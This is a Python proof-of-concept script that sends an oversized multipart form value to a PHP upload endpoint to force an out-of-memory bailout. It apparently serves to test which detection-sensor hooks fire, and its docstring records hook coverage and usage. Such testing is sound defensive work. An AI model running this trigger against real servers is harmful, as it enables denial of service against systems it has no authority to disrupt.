#!/usr/bin/env python3
"""trigger-regvar-arraybomb.py

Attacker-sized VALUE in a single multipart form field, driving the
zend_string allocation in rfc1867_register_variable_ex() past
memory_limit.  This hits R2 in the proposed sensor's match table
(val->len oversize) and the general OOM-bailout code path.

Note: the earlier version of this PoC used a deeply-nested name
("a[0][1]...[N]") targeting R3.  That is defeated by PHP's default
max_input_nesting_level=64, so the primitive never forms.  Wide
allocation of a single big VALUE sidesteps that limit cleanly.

Hook coverage (unpatched PHP, e.g. 8.5.4):

  session-callback hook (php2shell_sensor): MISS
      no "[]" / UPLOAD_PROGRESS sentinel in the field name.
  zend-bailout hook (php_sensor), trigger=oom: FIRES on OOM in
      register_variable_ex's value-string allocation.

Usage:
    ./trigger-regvar-arraybomb.py http://target:port/upload.php [value_mb]

Default value_mb = 14 MB (just under the demo target's memory_limit
of 16M so one allocation tips the ceiling).
"""
import sys, requests

def main():
    if len(sys.argv) < 2:
        print(__doc__); sys.exit(1)
    target   = sys.argv[1]
    value_mb = int(sys.argv[2]) if len(sys.argv) > 2 else 14

    value = 'V' * (value_mb * 1024 * 1024)
    body = (
        b'--X\r\n'
        b'Content-Disposition: form-data; name="f"\r\n\r\n'
        + value.encode() +
        b'\r\n--X--\r\n'
    )
    print(f'[*] POST {target}  value_len={len(value):,}  body_len={len(body):,}')
    try:
        r = requests.post(target,
            headers={'Content-Type': 'multipart/form-data; boundary=X'},
            data=body, timeout=30)
        print(f'[*] status={r.status_code}  resp_len={len(r.text)}')
    except requests.exceptions.ConnectionError as e:
        print(f'[*] ConnectionError (likely bailout): {e.__class__.__name__}')

if __name__ == '__main__':
    main()
